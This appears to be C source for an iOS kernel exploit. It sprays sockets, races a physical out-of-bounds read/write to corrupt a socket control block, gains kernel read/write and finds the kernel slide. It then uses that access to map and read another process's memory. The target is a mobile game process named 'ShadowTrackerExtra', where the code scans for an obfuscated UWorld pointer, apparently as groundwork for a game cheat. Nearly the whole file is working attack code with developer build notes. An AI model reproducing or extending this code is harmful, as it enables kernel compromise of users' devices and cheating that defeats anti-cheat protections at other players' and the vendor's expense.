#include "poc.h"

#include <mach-o/dyld.h>
#include <mach/mach_time.h>
#include <pthread.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#include "free_thread.h"
#include "kmem.h"
#include "krw.h"
#include "phys_oob.h"
#include "map_walk.h"
#include "smr.h"
#include "scan_ptov.h"
#include "xpf_bridge.h"
#include "vmmap.h"
#include "proc_walk.h"
#include "socket.h"
#include "surface.h"
#include "utils.h"

/* 目标游戏进程名关键字（sysctl 枚举时做子串匹配） */
#ifndef GAME_PROC_HINT
#define GAME_PROC_HINT "ShadowTrackerExtra"
#endif

offsets_t g_offsets;
pe_context_t g_ctx;

kern_return_t pe_init(void) {
    // creates read and write fd
    init_target_file();
    if (g_ctx.executable_name == NULL) {
        uint32_t size = 0x1024;
        char* executable_path = calloc(1, size);
        _NSGetExecutablePath(executable_path, &size);
        char* executable_name = strrchr(executable_path, '/');
        if (executable_name != NULL) {
            executable_name = executable_name + 1;
        } else {
            executable_name = executable_path;
        }
        // save our executable name, since it's the oracle for inpcb
        g_ctx.executable_name = strdup(executable_name);
        free(executable_path);
    }

    // original allocs 1 page, we don't need that much
    g_ctx.shared = calloc(1, sizeof(free_thread_shared_t));
    // create the free thread
    pthread_create(&g_ctx.free_thread, NULL, free_thread_worker, g_ctx.shared);
    g_ctx.free_thread_started = true;

    LOG("free_thread_shared: %p", g_ctx.shared);
    return KERN_SUCCESS;
}

kern_return_t pe_v1(void) {
    /*
     * 原实现：0x1000 * 0x10 = 0x10000 页 = 1GB 搜索空间，8 个 mapping。
     * 每个 mapping 都会 surface_mlock(128MB) 把物理页钉成 wired，
     * 8 个累计 1GB —— 在 A16(6/8GB) 上会触发 jetsam / 内核内存压力重启。
     * 实测第 1 个 mapping 就能命中 PCB，所以收敛到 1 个 mapping(128MB)。
     */
    /*
     * BUILD 48：退回 BUILD 44 的取值（0x2000 页 = 128MB / 1 个 mapping）。
     * BUILD 47 试过 256MB，现象与 44 无法区分，为了「只改一个变量」先还原。
     */
    uint64_t n_of_total_search_mapping_pages = 0x1000;   /* BUILD 50: 128MB -> 64MB，降低 wired 压力 */
    // if (g_ctx.is_a18_devices) {
    //     n_of_total_search_mapping_pages = 0x10 * 0x10;
    // }

    /*
     * BUILD 51：search_mapping_size 必须从总页数推导。
     * BUILD 50 把总页数改成 0x1000(64MB)，这里还写死 0x2000(128MB)，
     * 于是 n_of_search_mappings = 64MB / 128MB = 0（整数除法）：
     * 一个 mapping 都没建，一轮扫描都没进，日志里连
     * "looking in search mapping" 都不出现，两轮全空转。
     */
    uint64_t search_mapping_size = n_of_total_search_mapping_pages * vm_page_size;
    // if (g_ctx.is_a18_devices) {
    //     search_mapping_size = (0x10 * vm_page_size) / 4;
    // }

    // 0x40000000 -> 1gib
    uint64_t total_search_mapping_size = n_of_total_search_mapping_pages * vm_page_size;

    // 8
    uint64_t n_of_search_mappings = total_search_mapping_size / search_mapping_size;
    if (n_of_search_mappings == 0) {
        n_of_search_mappings = 1;   /* 兜底：绝不允许 0 个 mapping 空转 */
        LOG_ERR("pe_v1: n_of_search_mappings 算成 0，强制改成 1（total=0x%llx size=0x%llx）",
                (unsigned long long)total_search_mapping_size,
                (unsigned long long)search_mapping_size);
    }

    /* BUILD 51：把算出来的关键参数打出来，避免再次出现「0 个 mapping 空转」 */
    LOG_K("pe_v1: 搜索空间 total=0x%llx mapping=0x%llx 个数=%llu 页大小=0x%llx",
          (unsigned long long)total_search_mapping_size,
          (unsigned long long)search_mapping_size,
          (unsigned long long)n_of_search_mappings,
          (unsigned long long)vm_page_size);

    // 0xf00
    uint8_t* read_buffer = calloc(1, g_ctx.oob_size);
    uint8_t* write_buffer = calloc(1, g_ctx.oob_size);

    // creates physically contiguous mapping in purple gfx mem and sets marker on it
    // 2 pages since first one is "in bounds" and the second one will be replaced with
    // a non-contiguous page in the race (hopefully)
    uint64_t contiguous_mapping_size = 2 * vm_page_size;
    kern_return_t init_kr = cs_init(contiguous_mapping_size);
    if (init_kr != KERN_SUCCESS) {
        LOG_ERR("pe_v1: 物理连续映射建立失败: %s (%d)", mach_error_string(init_kr), init_kr);
        free(read_buffer);
        free(write_buffer);
        return init_kr;
    }

    // commenting this out since it's only for A18

    /*
    mach_vm_address_t wired_mapping = 0;
    mach_vm_size_t wired_mapping_size = 0xC0000000;  // original is 3 * 1024 * 1024 * 1024
    if (g_ctx.is_a18_devices) {
        kern_return_t kr = mach_vm_allocate(mach_task_self(), &wired_mapping, wired_mapping_size, VM_FLAGS_ANYWHERE);
        if (kr != KERN_SUCCESS) {
            free(read_buffer);
            free(write_buffer);
            return kr;
        }
        LOG("wired_mapping: %#llx", wired_mapping);
    }
    */

    uint64_t target_inp_gencnt_list[MAX_SOCKETS_COUNT] = {0};  // generation count of this instance, every inpcb gets a generation number
    size_t target_inp_gencnt_count = 0;

    int max_rounds = g_ctx.oob_max_attempts > 0 ? g_ctx.oob_max_attempts : 3;
    for (int round = 0; round < max_rounds; round++) {
        g_ctx.oob_attempts = round + 1;
        if (!KRW_ALIVE()) {
            LOG_ERR("pe_v1: KRW 已失效，停止物理 OOB 重试");
            free(read_buffer);
            free(write_buffer);
            return KERN_FAILURE;
        }
        LOG_K("pe_v1: 第 %d/%d 轮物理 OOB 尝试", round + 1, max_rounds);
        /*
         * BUILD 52（卡点 A 的唯一变量）：
         * give_up 是粘滞标志，旧版一旦被 free 线程置位就永久短路
         * cs_read / cs_write，而且入口不打日志。
         * 每轮开始前清零，让「上一轮被判定不可用」不影响本轮。
         * 这行日志同时给出 free_ready，用来区分「gate 短路」与「线程已死」。
         */
        cs_gate_reset("pe_v1 round start");
        if (round > 0) {
            usleep(800 * 1000);   /* 两轮之间冷却 0.8s，让 socket/映射状态沉淀一下 */
        }
        // again, only for A18
        /*
        if (g_ctx.is_a18_devices) {
            surface_mlock(wired_mapping, wired_mapping_size);
            for (uint64_t s = 0; s < (wired_mapping_size / vm_page_size); s++) {
                memcpy((void*)(wired_mapping + s * vm_page_size), &(uint64_t){0}, sizeof(uint64_t));
            }
        }
        */

        mach_vm_address_t search_mappings[n_of_search_mappings];
        size_t search_mappings_count = 0;
        for (uint64_t s = 0; s < n_of_search_mappings; s++) {
            mach_vm_address_t search_mapping_address = 0;
            // allocate 128mb * number of search mappings
            // these allocations are NOT contiguous
            kern_return_t kr = mach_vm_allocate(mach_task_self(), &search_mapping_address, search_mapping_size, VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR);
            if (kr != KERN_SUCCESS) {
                free(read_buffer);
                free(write_buffer);
                return kr;
            }

            // place marker on start of each page
            for (uint64_t k = 0; k < search_mapping_size; k += vm_page_size) {
                memcpy((void*)(search_mapping_address + k), &g_ctx.random_marker, sizeof(g_ctx.random_marker));
            }

            // save the address of the mapping onto the search mappings array
            search_mappings[search_mappings_count++] = search_mapping_address;
        }

        g_ctx.socket_ports_count = 0;

        uint64_t open_max = MAX_OPEN_FDS;  // bsd/sys/syslimits.h
        uint64_t maxfiles = 3 * open_max;  // bsd/conf/param.c
        uint64_t leeway = 4096 * 2;        // I have no idea
        // maxfiles - leeway = 22528 -> 0x5800 aka MAX_SOCKETS_COUNT, why
        // this limit seems arbitrary?
        // spray sockets, save pcb gencnt
        for (uint64_t socket_count = 0; socket_count < (maxfiles - leeway); socket_count++) {
            uint64_t port = spray_socket();
            if (port == UINT64_MAX) {
                LOG("failed to spray sockets: %#lx", g_ctx.socket_ports_count);
                break;
            }
        }

        // these are the start and end pcb gencnts
        // they are allocated in incrementing order
        uint64_t start_pcb_id = g_ctx.socket_pcb_ids[0];
        uint64_t end_pcb_id = g_ctx.socket_pcb_ids[g_ctx.socket_ports_count - 1];
        LOG("socket_ports_count: %#lx", g_ctx.socket_ports_count);
        LOG("start_pcb_id: %#llx", start_pcb_id);
        LOG("end_pcb_id: %#llx", end_pcb_id);

        bool success = false;
        bool aborted = false;
        // 8 search mappings
        for (size_t s = 0; s < search_mappings_count; s++) {
            mach_vm_address_t search_mapping_address = search_mappings[s];
            LOG("looking in search mapping: %lu", s);

            memory_object_size_t memory_object_size = search_mapping_size;
            mach_port_t memory_object = MACH_PORT_NULL;
            // create a memory entry with mapping size at allocated search mapping address s we allocated last loop
            kern_return_t kr = mach_make_memory_entry_64(mach_task_self(), &memory_object_size, search_mapping_address, VM_PROT_DEFAULT, &memory_object, MACH_PORT_NULL);
            if (kr != KERN_SUCCESS) {
                free(read_buffer);
                free(write_buffer);
                return kr;
            }

            /*
             * BUILD 50：mlock 失败就绝对不要进入竞态。
             * 页没被钉住时，竞态拿到的页会被系统回收 -> 内核崩（开着游戏时的典型现象）。
             */
            if (!surface_mlock(search_mapping_address, search_mapping_size)) {
                LOG_ERR("pe_v1: mlock 失败，跳过本 mapping（不进入竞态）");
                mach_port_deallocate(mach_task_self(), memory_object);
                continue;
            }

            // start the party
            uint64_t seeking_offset = 0;

            // seeking offset increases by page_size, until search_mapping_size
            // since search_mapping_size is 0x8000000, we can loop 0x2000 times
            LOG_DEBUG("search mapping size %#llx", search_mapping_size);
            // NOTE:
            // fix mach_vm_map err on free thread, we'd try to map outside memory object
            while (seeking_offset <= search_mapping_size - contiguous_mapping_size) {  // contiguous_mapping_size
                if (!KRW_ALIVE() ||
                    atomic_load_explicit(&g_ctx.shared->give_up, memory_order_acquire)) {
                    /* BUILD 54：把「扫到哪」打出来 —— 预算耗尽时才知道覆盖率够不够 */
                    LOG_K("pe_v1: 物理 OOB 已被判定不可用，跳出扫描（已扫 offset=0x%llx，第 %llu/%llu 页，本轮成功读 %llu 次）",
                          (unsigned long long)seeking_offset,
                          (unsigned long long)(seeking_offset / vm_page_size),
                          (unsigned long long)(search_mapping_size / vm_page_size),
                          (unsigned long long)g_ctx.success_read_count);
                    aborted = true;
                    break;
                }
                // memory_object -> memory entry at search_mapping_address (VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR)
                // oob_size -> 0xf00, oob_offset -> 0x100
                kr = cs_read(memory_object, seeking_offset, g_ctx.oob_size, g_ctx.oob_offset, read_buffer);
                if (kr == KERN_SUCCESS) {
                    // LOG_DEBUG("Finding and corrupting socket...");
                    if (find_and_corrupt_socket(memory_object, seeking_offset, read_buffer, write_buffer, target_inp_gencnt_list, &target_inp_gencnt_count, false) == KERN_SUCCESS) {
                        success = true;
                        break;
                    }
                }
                seeking_offset += vm_page_size;
            }

            // NOTE:
            // I don't think this will do anything worth
            // since I've never had a success pass first mapping
            // unless when we never find target, this would
            // help with memory pressure?
            // surface_munlock(search_mapping_address);
            // 失败路径释放 IOSurface 引用，让系统有机会回收 wired 页，
            // 避免多个 mapping 的 mlock 累积把整机内存压垮
            if (!success) {
                surface_munlock(search_mapping_address);
            }

            kr = mach_port_deallocate(mach_task_self(), memory_object);
            if (kr != KERN_SUCCESS) {
                free(read_buffer);
                free(write_buffer);
                return kr;
            }

            if (success) {
                break;
            }
            if (aborted) {
                LOG_K("pe_v1: 放弃本轮剩余 mapping（避免继续消耗内核资源）");
                break;
            }
        }

        /*
         * BUILD 49：把 BUILD 40 的「失败不清理」撤回。
         *
         * 40 照抄了 Core 的 krw_sockets_leak_forever，失败后直接 return，
         * 结果进程继续持有 22528 个 socket + 128MB wired 映射：
         *   · 用户划掉 App 时，内核要一次性回收 2 万个 inpcb -> 崩溃（跑完就重启）
         *   · 上一次的泄漏还在，下一次启动就踩脏状态 -> 秒重启
         * BUILD 34（唯一稳定版本）每次失败都会走下面这段清理，所以能连续跑。
         * 这里恢复它：失败也要把 socket 和映射还回去，保证每次启动都是干净的。
         */
        if (!success) {
            LOG_ERR("本轮未成功，执行清理（释放 socket / 映射），保持系统干净");
        }

        // deallocate fileport_makeport sockets
        // at this point the target sockets are already back to being fd
        sockets_release();

        // deallocate search mappings
        while (search_mappings_count > 0) {
            mach_vm_address_t search_mapping_address = search_mappings[--search_mappings_count];
            mach_vm_deallocate(mach_task_self(), search_mapping_address, search_mapping_size);
        }

        // if (g_ctx.is_a18_devices) {
        //     surface_munlock(wired_mapping);
        // }

        if (success) {
            break;
        }

        /* 本轮没成功：如果物理 OOB 已被判死，就别再重来一轮了 */
        if (!KRW_ALIVE() ||
            atomic_load_explicit(&g_ctx.shared->give_up, memory_order_acquire)) {
            LOG_K("pe_v1: 物理 OOB 判定不可用（kr=%llu 失败 %llu 次），停止重试",
                  (unsigned long long)atomic_load_explicit(&g_ctx.shared->last_kr, memory_order_relaxed),
                  (unsigned long long)atomic_load_explicit(&g_ctx.shared->fail_count, memory_order_relaxed));
            free(read_buffer);
            free(write_buffer);
            return KERN_FAILURE;
        }
    }

    free(read_buffer);
    free(write_buffer);
    return KERN_SUCCESS;
}

kern_return_t pe(void) {
    char* device_machine = get_device_machine();
    // kern_return_t kr = KERN_SUCCESS;

    // I didn't add support for pe_v2, I don't have a test device
    if (strstr(device_machine, "iPhone17,") != NULL) {
        // LOG("running on A18 devices");
        // g_ctx.is_a18_devices = true;
        // sleep(8);
        // pe_init();
        // pe_v2();
    } else {
        LOG("running on non-A18 devices");
        pe_init();
        /*
         * BUILD 44：pe_v1 的返回值以前被丢掉了，导致 OOB 明明失败，
         * pe() 仍然一路往下走（拿 0 号 fd 去 setsockopt → "Socket operation on non-socket"）。
         * 这里把失败透传出去，让 clearsword_run 直接 cleanup。
         */
        kern_return_t v1_kr = pe_v1();
        if (v1_kr != KERN_SUCCESS) {
            LOG_ERR("pe_v1 失败 kr=%d (%s)，停止后续所有内核操作",
                    (int)v1_kr, mach_error_string(v1_kr));
            atomic_store_explicit(&g_ctx.shared->go_sync, 0, memory_order_seq_cst);
            atomic_store_explicit(&g_ctx.shared->race_sync, 1, memory_order_seq_cst);
            pthread_join(g_ctx.free_thread, NULL);
            LOG("highiest_success_idx: %llu", g_ctx.highiest_success_idx);
            LOG("success_read_count: %llu", g_ctx.success_read_count);
            return v1_kr;
        }
    }

    // not going to fix typo to keep it close to original
    LOG("highiest_success_idx: %llu", g_ctx.highiest_success_idx);
    LOG("success_read_count: %llu", g_ctx.success_read_count);

    // cleanup
    atomic_store_explicit(&g_ctx.shared->go_sync, 0, memory_order_seq_cst);
    atomic_store_explicit(&g_ctx.shared->race_sync, 1, memory_order_seq_cst);
    pthread_join(g_ctx.free_thread, NULL);

    // we have stable rw, we can close the fds now
    close(g_ctx.write_fd);
    close(g_ctx.read_fd);
    g_ctx.control_socket_pcb = early_kread64(g_ctx.rw_socket_pcb + 0x20);

    // we may need to tweak this for different ios versions
    uint64_t pcbinfo_pointer = early_kread64(g_ctx.control_socket_pcb + 0x38);
    uint64_t ipi_zone = early_kread64(pcbinfo_pointer + 0x68);
    uint64_t zv_name = early_kread64(ipi_zone + 0x10);

    uint64_t kernel_base = zv_name & 0xFFFFFFFFFFFFC000;
    while (true) {
        if (early_kread64(kernel_base) == 0x100000cfeedfacf) {
            // tweak this for 15 and below
            uint64_t hdr = early_kread64(kernel_base + 0x8);
            // filetype and cpusubtype
            if (hdr == 0xc00000002 || hdr == 0xB00000000) {
                break;
            }
        }
        kernel_base -= vm_page_size;
    }

    g_ctx.kernel_base = kernel_base;
    g_ctx.kernel_slide = kernel_base - 0xfffffff007004000;

    // real cleanup
    if (!krw_sockets_leak_forever()) {
        LOG_ERR("socket KRW 引用计数加固失败，后续读写不可靠");
        return KERN_FAILURE;
    }
    return KERN_SUCCESS;
}

/* BUILD 28 的写路径开关：
 *   1 = 阶段 A~E 全过之后执行映射（会写 3 个 8 字节）
 *   0 = 只跑阶段 A~E（纯只读），用来反复确认真机上 vm_map/vmgetptr 稳定
 * 想先跑一次只读版就把下面这行改成 0。 */
#ifndef VM_BUILD28_ALLOW_WRITE
#define VM_BUILD28_ALLOW_WRITE 1
#endif

/* ============================================================
 * BUILD 28：lara vm.m 移植验证
 *   阶段 A/B  vm_map header + 单步遍历（每步校验指针，1 次内核读/entry）
 *   阶段 C    指针压缩基址自检（只解 32 位值，不 deref vm_object）
 *   阶段 D    vmgetptr（只读）
 *   阶段 E    vm_object 头校验（只读 size / ref_count）
 *   阶段 F    映射并读取（写 entry；前置全部通过才执行）
 * ============================================================ */

/* 本次 vm 阶段的结果，供最后一屏摘要打印（屏幕看不全时靠这行判断） */
static const char *g_vm_note = "未执行";

static bool clearsword_macho_check(uint64_t addr, const char *tag) {
    if (addr == 0) {
        return false;
    }
    uint8_t b[0x20];
    memset(b, 0, sizeof(b));
    memcpy(b, (const void *)addr, sizeof(b));

    uint32_t magic = 0, cputype = 0, cpusub = 0, filetype = 0, ncmds = 0;
    memcpy(&magic, b + 0, 4);
    memcpy(&cputype, b + 4, 4);
    memcpy(&cpusub, b + 8, 4);
    memcpy(&filetype, b + 12, 4);
    memcpy(&ncmds, b + 16, 4);

    LOG_K("  [%s] 0x%llx: magic=0x%08x cputype=0x%x cpusub=0x%x filetype=%u ncmds=%u",
          tag, (unsigned long long)addr, magic, cputype, cpusub, filetype, ncmds);

    bool ok = (magic == 0xFEEDFACF || magic == 0xCFFAEDFE);
    if (ok) {
        LOG_K("  ★ 读到 Mach-O 头（CPU_TYPE=0x%x, filetype=%u）—— 游戏用户态内存打通了",
              cputype, filetype);
    } else {
        LOG_ERR("  [%s] 不是 Mach-O 头，数据不对", tag);
    }
    return ok;
}

/*
 * BUILD 35：在 __common/__bss 里找 GWorld 加密块。
 * blob+0x80 起是 64 个 dword 索引（游戏写进去的），必须都 < 0x200 且互不相同；
 * 按索引从 blob 里取字节拼成 8 字节，应该是合法的游戏堆指针。
 */
static uint64_t scan_gworld_blob(const uint8_t *buf, uint64_t len, uint64_t base,
                                 uint64_t *out_blob, uint64_t *out_slot) {
    if (!buf || len < 0x200) {
        return 0;
    }
    uint64_t hits = 0;
    for (uint64_t i = 0; i + 0x200 <= len; i += 8) {
        const uint32_t *tab = (const uint32_t *)(buf + i + 0x80);
        uint8_t seen[64];
        memset(seen, 0, sizeof(seen));
        int distinct = 0;
        bool ok = true;
        for (int k = 0; k < 64; k++) {
            uint32_t v = tab[k];
            if (v >= 0x200) {
                ok = false;
                break;
            }
            uint32_t byte = v >> 3;
            uint8_t bit = (uint8_t)(1u << (v & 7));
            if (!(seen[byte] & bit)) {
                seen[byte] |= bit;
                distinct++;
            }
        }
        if (!ok || distinct < 48) {
            continue;
        }

        uint64_t v = 0;
        for (int k = 0; k < 64; k++) {
            v |= (uint64_t)buf[i + tab[k]] << (8 * k);
        }
        if (v < 0x100000000ULL || v >= 0x8000000000ULL || (v & 7) != 0) {
            continue;
        }
        LOG_K("    blob 候选 @0x%llx -> slot=0x%llx", (unsigned long long)(base + i),
              (unsigned long long)v);
        if (hits == 0) {
            if (out_blob) {
                *out_blob = base + i;
            }
            if (out_slot) {
                *out_slot = v;
            }
        }
        if (++hits >= 4) {
            break;
        }
    }
    return hits;
}

static void clearsword_vm_stage(uint64_t game_map) {
    vm_kread_reset();
    g_vm_note = "执行中";

    LOG_K("");
    LOG_K("=== 阶段 A: vm_map header 只读探测 ===");
    LOG_K("game_map = 0x%llx", (unsigned long long)game_map);
    if (!vm_is_kernel_ptr(game_map)) {
        LOG_ERR("game_map 不是内核指针，停止");
        g_vm_note = "game_map 非法";
        return;
    }

    vmentry_info_t entries[32];
    memset(entries, 0, sizeof(entries));
    int n = vm_map_dump(game_map, entries, 32);
    LOG_K("阶段 A/B 完成：走过 %d 条 entry，累计内核读 %d 次", n, vm_kread_count());
    if (n <= 0) {
        LOG_ERR("连 header 都没读到，停止（未做任何解引用）");
        g_vm_note = "header 读失败";
        return;
    }

    /* 目标：主二进制 __TEXT（地址最低、且不是 __PAGEZERO 的那条） */
    vmentry_info_t *target = NULL;
    for (int i = 0; i < n && i < 32; i++) {
        uint64_t s = entries[i].start;
        uint64_t e = entries[i].end;
        if (s >= 0x1000ULL && s < 0x200000000ULL && (e - s) >= (uint64_t)vm_page_size) {
            target = &entries[i];
            break;
        }
    }
    if (!target) {
        uint64_t best = 0;
        for (int i = 0; i < n && i < 32; i++) {
            uint64_t sz = entries[i].end - entries[i].start;
            if (sz > best) {
                best = sz;
                target = &entries[i];
            }
        }
    }
    if (!target) {
        LOG_ERR("没有可用作目标的 entry（全是 __PAGEZERO？）");
        g_vm_note = "无可用 entry";
        return;
    }

    LOG_K("");
    LOG_K("=== 阶段 B: 选定目标 entry ===");
    LOG_K("  目标区间 = 0x%llx - 0x%llx (size=0x%llx) entry=0x%llx",
          (unsigned long long)target->start, (unsigned long long)target->end,
          (unsigned long long)(target->end - target->start),
          (unsigned long long)target->entry);

    LOG_K("");
    LOG_K("=== 阶段 C: 指针压缩基址自检（不 deref vm_object）===");
    vm_packcheck_t pc;
    memset(&pc, 0, sizeof(pc));
    /*
     * BUILD 43：自检只是「解压基址可信度」的旁证，不是正确性前提 ——
     * 真正写 entry 时用的是游戏 entry 自带的 packedRaw，由内核自己解。
     * 所以只要拿到 ≥3 条合法样本，就降级为警告继续走，别把整条链路卡死。
     */
    if (!vm_pack_selfcheck(entries, (n < 32) ? n : 32, &pc)) {
        LOG_ERR("  自检未达标：样本 %d 条，合法 %d 条，对象区间 0x%llx - 0x%llx",
                pc.samples, pc.sane,
                (unsigned long long)pc.min, (unsigned long long)pc.max);
        if (pc.samples >= 3 && pc.sane >= 3) {
            LOG_K("  → 降级为警告（有 %d 条合法样本），继续执行后续阶段",
                  pc.sane);
            g_vm_note = "压缩基址自检降级通过";
        } else {
            LOG_ERR("  → 合法样本不足，停止（不做任何 dereference）");
            g_vm_note = "压缩基址自检失败";
            return;
        }
    } else {
    LOG_K("  样本 %d 条，合法 %d 条，对象聚在 0x%llx - 0x%llx",
          pc.samples, pc.sane,
          (unsigned long long)pc.min, (unsigned long long)pc.max);
    LOG_K("  → 基址 0x%llx 通过", (unsigned long long)VM_PP_BASE);
    }

    LOG_K("");
    LOG_K("=== 阶段 D: vmgetptr（只读）===");
    vmobj_t obj;
    memset(&obj, 0, sizeof(obj));
    if (!vm_getptr(game_map, target->start, &obj)) {
        LOG_ERR("vmgetptr 失败，停止");
        g_vm_note = "vmgetptr 失败";
        return;
    }
    /* 目标的 vm_object 必须落在阶段 C 观察到的对象簇里，否则大概率解包错了 */
    {
        uint64_t lo = (pc.min > 0x4000000ULL) ? (pc.min - 0x4000000ULL) : 0;
        uint64_t hi = pc.max + 0x4000000ULL;
        if (obj.address < lo || obj.address > hi) {
            LOG_ERR("  目标 object 0x%llx 不在对象簇 0x%llx - 0x%llx 内，停止",
                    (unsigned long long)obj.address,
                    (unsigned long long)pc.min, (unsigned long long)pc.max);
            g_vm_note = "object 不在对象簇";
            return;
        }
        LOG_K("  目标 object 在对象簇内（0x%llx - 0x%llx）",
              (unsigned long long)pc.min, (unsigned long long)pc.max);
    }

    LOG_K("");
    LOG_K("=== 阶段 E: vm_object 头校验（只读）===");
    if (!vm_object_probe(&obj)) {
        LOG_ERR("vm_object 头不可信，停在只读阶段");
        g_vm_note = "object 头不可信";
        return;
    }

    LOG_K("");
    bool got = false;
    vmshmem_t shm;
    memset(&shm, 0, sizeof(shm));
#if VM_BUILD28_ALLOW_WRITE
    LOG_K("=== 阶段 F: 映射并读取（Mach-O 自检）===");
    if (!vm_map_remote_page(game_map, target->start, &shm)) {
        LOG_ERR("映射失败（entry 没被改动，或已回滚）");
        g_vm_note = "映射失败";
        return;
    }
    LOG_K("  路径      = %s", shm.lara_path ? "lara named-entry + mach_vm_map"
                                             : "self entry hijack");
    LOG_K("  远端地址  = 0x%llx", (unsigned long long)shm.remoteAddress);
    LOG_K("  本地读点  = 0x%llx", (unsigned long long)shm.localAddress);
    LOG_K("  本地缓冲  = 0x%llx", (unsigned long long)shm.localBuf);

    got = clearsword_macho_check(shm.localAddress, "主读点");
    if (!got && shm.localBuf && shm.localBuf != shm.localAddress) {
        got = clearsword_macho_check(shm.localBuf, "备用读点");
    }
#else
    LOG_K("=== 阶段 F: 已跳过（VM_BUILD28_ALLOW_WRITE=0，只读模式）===");
#endif

    #if 0  /* BUILD 61: 阶段 G（段表打印）已裁掉 */
/* ---------- 阶段 G（BUILD 29）：Mach-O 头 + 段表 ---------- */
    if (got) {
        LOG_K("");
        LOG_K("=== 阶段 G: Mach-O 头 + 段表（多页读验证）===");
        const uint8_t *mh = (const uint8_t *)shm.localAddress;
        uint32_t magic = 0;
        uint32_t ncmds = 0;
        uint32_t sizeofcmds = 0;
        memcpy(&magic, mh + 0x00, 4);
        memcpy(&ncmds, mh + 0x10, 4);
        memcpy(&sizeofcmds, mh + 0x14, 4);
        LOG_K("  magic=0x%08x  ncmds=%u  sizeofcmds=0x%x",
              magic, (unsigned)ncmds, (unsigned)sizeofcmds);

        if (ncmds == 0 || ncmds > 4096 || sizeofcmds < 8 || sizeofcmds > 0x400000) {
            LOG_ERR("  load command 数量/长度不合理，跳过段表");
        } else {
            uint8_t *lcs = (uint8_t *)malloc(sizeofcmds);
            if (!lcs) {
                LOG_ERR("  malloc(%u) 失败", (unsigned)sizeofcmds);
            } else {
                if (!vm_read_remote(game_map, target->start + 0x20, lcs, sizeofcmds)) {
                    LOG_ERR("  vm_read_remote 读 load commands 失败");
                } else {
                    uint32_t off = 0;
                    int segs = 0;
                    for (uint32_t i = 0; i < ncmds && off + 8 <= sizeofcmds; i++) {
                        uint32_t cmd = 0;
                        uint32_t cmdsize = 0;
                        memcpy(&cmd, lcs + off, 4);
                        memcpy(&cmdsize, lcs + off + 4, 4);
                        if (cmdsize < 8 || off + cmdsize > sizeofcmds) {
                            LOG_ERR("  load command 越界 @%u，停止", (unsigned)off);
                            break;
                        }
                        if (cmd == 0x19 && cmdsize >= 0x48) {   /* LC_SEGMENT_64 */
                            char name[17];
                            memset(name, 0, sizeof(name));
                            memcpy(name, lcs + off + 0x08, 16);
                            uint64_t vmaddr = 0;
                            uint64_t vmsize = 0;
                            uint64_t fileoff = 0;
                            uint64_t filesize = 0;
                            memcpy(&vmaddr, lcs + off + 0x18, 8);
                            memcpy(&vmsize, lcs + off + 0x20, 8);
                            memcpy(&fileoff, lcs + off + 0x28, 8);
                            memcpy(&filesize, lcs + off + 0x30, 8);
                            LOG_K("  [%02d] %-16s vmaddr=0x%09llx vmsize=0x%-9llx fileoff=0x%llx filesize=0x%llx",
                                  segs++, name,
                                  (unsigned long long)vmaddr, (unsigned long long)vmsize,
                                  (unsigned long long)fileoff, (unsigned long long)filesize);
                        }
                        off += cmdsize;
                    }
                    LOG_K("  段表解析完成：%d 个 LC_SEGMENT_64，累计窗口映射 0x%llx 字节",
                          segs, (unsigned long long)vm_mapped_bytes());
                }
                free(lcs);
            }
        }
    }

    #endif

    /* ---------- 阶段 H（BUILD 35）：任意偏移窗口 + GWorld 扫描 ---------- */
    if (got) {
        LOG_K("");
        LOG_K("=== 阶段 H: 任意偏移窗口校准 + GWorld 扫描 ===");
        uint64_t base = target->start;
        LOG_K("  game base = 0x%llx  slide = 0x%llx",
              (unsigned long long)base, (unsigned long long)(base - 0x100000000ULL));

        if (!vm_calibrate_shift(game_map, base, 0x4000)) {
            LOG_ERR("  vme_offset 校准失败，阶段 H 停止");
        } else {
            /* 两个偏移来自离线 Mach-O 段表：vmaddr - __TEXT vmaddr */
            const uint64_t off_common = 0x111903800ULL - 0x100000000ULL;
            const uint64_t sz_common = 0x487710ULL;
            const uint64_t off_bss = 0x111D8AF80ULL - 0x100000000ULL;
            const uint64_t sz_bss = 0xC25E98ULL;

            uint64_t hits = 0;
            uint64_t slot = 0;
            uint64_t blob = 0;
            for (int pass = 0; pass < 2 && hits == 0; pass++) {
                uint64_t addr = base + (pass == 0 ? off_common : off_bss);
                uint64_t size = (pass == 0 ? sz_common : sz_bss);
                LOG_K("  扫描 %s：0x%llx + 0x%llx",
                      pass == 0 ? "__common" : "__bss",
                      (unsigned long long)addr, (unsigned long long)size);
                uint8_t *buf = (uint8_t *)malloc((size_t)size);
                if (!buf) {
                    LOG_ERR("  malloc 失败");
                    break;
                }
                if (!vm_read_remote_at(game_map, addr, buf, size)) {
                    LOG_ERR("  读取失败（跳过这段）");
                    free(buf);
                    continue;
                }
                hits = scan_gworld_blob(buf, size, addr, &blob, &slot);
                free(buf);
                LOG_K("  %s 扫完，命中 %llu",
                      pass == 0 ? "__common" : "__bss", (unsigned long long)hits);
            }

            if (hits > 0) {
                LOG_K("  → 找到候选，blob=0x%llx slot=0x%llx",
                      (unsigned long long)blob, (unsigned long long)slot);
                uint64_t uworld_ptr = 0;
                if (vm_read_remote_at(game_map, slot, &uworld_ptr, sizeof(uworld_ptr))) {
                    LOG_K("  slot[0x%llx] -> UWorld 指针槽 = 0x%llx",
                          (unsigned long long)slot, (unsigned long long)uworld_ptr);
                    if (uworld_ptr > 0x100000000ULL && uworld_ptr < 0x8000000000ULL) {
                        uint64_t head[8];
                        memset(head, 0, sizeof(head));
                        if (vm_read_remote_at(game_map, uworld_ptr, head, sizeof(head))) {
                            for (int i = 0; i < 8; i++) {
                                LOG_K("  UWorld+0x%02x: %016llx", i * 8,
                                      (unsigned long long)head[i]);
                            }
                            LOG_K("  UWorld+0x30 PersistentLevel = 0x%llx",
                                  (unsigned long long)head[6]);
                            LOG_K("  UWorld+0x38 NetDriver       = 0x%llx",
                                  (unsigned long long)head[7]);
                        }
                    } else {
                        LOG_ERR("  槽里的值不像堆指针");
                    }
                }
            } else {
                LOG_ERR("  没找到 GWorld 加密块（这一版可能没用这套混淆）");
            }
        }
    }

    LOG_K("");
    LOG_K("=== 最终结论 ===");
    g_vm_note = got ? "成功" : "未成功";
    LOG_K("  游戏用户态内存读取 = %s", got ? "成功" : "未成功");
    LOG_K("  本轮内核读 %d 次（预算上限 1000）", vm_kread_count());
    LOG_K("  累计窗口映射 0x%llx 字节（预算 0x%llx）",
          (unsigned long long)vm_mapped_bytes(), (unsigned long long)VM_READ_BUDGET);
